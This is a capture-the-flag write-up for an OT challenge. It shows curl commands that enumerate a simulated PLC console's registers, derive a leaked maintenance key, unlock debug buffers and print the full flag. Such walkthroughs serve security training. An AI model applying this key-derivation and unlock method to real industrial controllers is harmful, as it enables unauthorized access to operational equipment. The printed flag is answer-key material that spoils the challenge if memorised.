---
id: "EX-F64747"
title: "Baud Intentions"
date: "2026-10-11"
event: "KPMG CTF '26"
ctf: "KPMG CTF '26"
category: ot
field: ot
summary: "A controller’s diagnostic and maintenance interfaces exposed the security boundary between routine reads and service operations."
tags: ["firmware","access-control","ot"]
status: ended
draft: false
challengeNumber: 1
---

**Category:** OT / IoT  

**Interface:** PLCTERM-4 UART Console  

**Flag format:** `KPMG_CTF{}`

  

## Reconnaissance

  

The given HTTPS URL returned `ERR_SSL_PROTOCOL_ERROR`, so I tried the same host and port over plain HTTP:

  

```bash

curl -v --max-time 10 http://0.cloud.chals.io:11387/

```

  

This returned `HTTP/1.1 200 OK` from a Python/Werkzeug server. The page was a **PLCTERM-4 UART Console**, showing `115200 8N1`, `ttyUSB0`, and maintenance mode as `LOCKED`.

  

Inspecting the HTML/JavaScript showed that the terminal wasn't a real shell. It sent commands to a backend endpoint using `POST /cmd` with JSON such as `{"command":"help"}`. I used `curl` to interact with this endpoint directly.

  ![Pasted image 20261011010751](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011010751.png)
![Pasted image 20261011010807](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011010807.png)
![Pasted image 20261011010825](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011010825.png)
![Pasted image 20261011010837](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011010837.png)

  

I started with `help`, followed by `sysinfo`, `mem`, and `status` to identify the available commands, device details, and register layout:

  

```bash

curl -s http://0.cloud.chals.io:11387/cmd \

  -H 'Content-Type: application/json' \

  -d '{"command":"help"}'

```

  

The console supported `sysinfo`, `status`, `diag`, `mem`, `auth <key>`, and `read <register>`. The useful findings were:

  

- Firmware: `2.3.1-OT`; serial: `SN-7743-ALPHA`

- Register range: `0x00–0x7F`

- Runtime telemetry: `0x40–0x49`

- Reserved: `0x4A–0x4C`

- Maintenance/debug: `0x4D–0x4F` (`LOCKED`)

  
![Pasted image 20261011011421](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011011421.png)

Purpose: The key finding that allowed us to derive `MAINT-7743`

  

## Checking access restrictions

  

I tried reading the reserved registers `0x4A–0x4C` and configuration register `0x50`, but they returned `no data or reserved`. Reading `0x4D` returned `ACCESS DENIED — not authenticated`, while `diag` reported an unauthenticated session. The `auth` command required a key, and `auth test` was rejected.

  

I also tried decimal register addresses. `read 77` did not behave like `read 0x4D`, and `read 64` did not behave like `read 0x40`. This suggested the interface expected hexadecimal-style register identifiers, not that decimal input bypassed the check.

  

## Finding the maintenance key

  

Since `status` only showed a few telemetry values, I checked the entire `0x40–0x49` range:

  

```bash

for n in {40..49}; do

  curl -s http://0.cloud.chals.io:11387/cmd \

    -H 'Content-Type: application/json' \

    -d "{\"command\":\"read 0x$n\"}"

  echo

done

```

  

Most registers returned operational values, including a UART RX counter at `0x45`. But register **`0x48` leaked the service-key format**:

  

```text

[READ] 0x48 = LEGACY_SERVICE_KEY: MAINT-<UNIT>

```

  

From `sysinfo`, the serial was `SN-7743-ALPHA`, so I used `7743` as the unit identifier and formed the candidate key `MAINT-7743`.

  
![Pasted image 20261011011442](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011011442.png)
  

## Authentication and diagnostics

  

I authenticated and saved the returned session cookie:

  

```bash

curl -s -i -c plc_cookies.txt \

  http://0.cloud.chals.io:11387/cmd \

  -H 'Content-Type: application/json' \

  -d '{"command":"auth MAINT-7743"}'

```

  

The server replied `[AUTH] Key accepted. Session elevated.` and set a `session` cookie. However, `read 0x4D` still returned `LOCKED — run diag sequence first`, meaning authentication alone wasn't enough.

![Pasted image 20261011012135](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011012135.png)
  

Running `diag --help` revealed `--verbose` and `--raw`. `diag --verbose` alone failed, but combining both flags ran the full diagnostic and reported debug buffers `0x4D`, `0x4E`, and `0x4F` as `UNLOCKED`.

  

The first read after diagnostics was still locked. I had sent the old cookie with `-b`, but hadn't saved the new one. I reran the diagnostic with **both `-b` and `-c`**:

  

```bash

curl -s -i -b plc_cookies.txt -c plc_cookies.txt \

  http://0.cloud.chals.io:11387/cmd \

  -H 'Content-Type: application/json' \

  -d '{"command":"diag --verbose --raw"}'

```

  

The updated session cookie contained the state `authenticated=true` and `diag_done=true`, allowing subsequent reads to retain the diagnostic unlock.

  
![Pasted image 20261011012240](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011012240.png)
  

## Flag recovery

  

With the updated session, I read all three debug buffers:

  

```bash

for r in 4D 4E 4F; do

  curl -s -b plc_cookies.txt -c plc_cookies.txt \

    http://0.cloud.chals.io:11387/cmd \

    -H 'Content-Type: application/json' \

    -d "{\"command\":\"read 0x$r\"}"

  echo

done

```

  

The buffers returned raw hex bytes and their ASCII `Data` values:

  

```text

0x4D: KPMG_CTF{AFkMuSxn3

0x4E: x1hRQjmf7X5rZzZPpM

0x4F: 1KrD4NCAUBqL42Pw}

```

  

Concatenating the three fragments in register order gave the flag. No additional decoding was needed.

  
![Pasted image 20261011012452](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011012452.png)

![Pasted image 20261011012501](/experiments/vault-kpmg-ot-1-baud-intentions/Pasted%20image%2020261011012501.png)

**Flag:** `KPMG_CTF{AFkMuSxn3x1hRQjmf7X5rZzZPpM1KrD4NCAUBqL42Pw}`

  

## Takeaway

  

The issue was an **information leak in a readable telemetry register**. Register `0x48` exposed the predictable maintenance-key format, and the public serial number supplied the unit ID. After authenticating, the documented diagnostic options unlocked debug buffers containing the flag. Preserving the updated session cookie was necessary to read them.
